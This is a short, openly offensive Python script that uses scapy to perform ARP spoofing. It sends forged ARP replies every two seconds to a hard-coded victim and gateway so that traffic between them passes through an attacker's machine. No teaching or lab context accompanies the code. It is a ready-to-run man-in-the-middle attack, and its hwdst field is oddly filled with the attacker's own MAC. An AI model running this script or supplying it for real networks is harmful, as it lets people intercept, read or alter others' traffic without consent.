from scapy.all import ARP, send
import time
# Victim and gateway IP addresses
victim_ip = "10.0.0.5"
gateway_ip = "10.0.0.1"
# Attacker's MAC address
attacker_mac = "00:11:22:33:44:55"
# ARP Spoofing - sending ARP replies to the victim and gateway
def spoof_arp(victim_ip, gateway_ip, attacker_mac):
    # ARP reply to the victim, claiming to be the gateway
    arp_reply_to_victim = ARP(op=2, pdst=victim_ip, psrc=gateway_ip, hwdst=attacker_mac)
    # ARP reply to gateway, claiming to be the victim
    arp_reply_to_gateway = ARP(op=2, pdst=gateway_ip, psrc=victim_ip, hwdst=attacker_mac)  
    while True:
        send(arp_reply_to_victim, verbose=False)
        send(arp_reply_to_gateway, verbose=False)
        time.sleep(2)  # Send ARP replies every 2 seconds
# Execute ARP spoofing
spoof_arp(victim_ip, gateway_ip, attacker_mac)
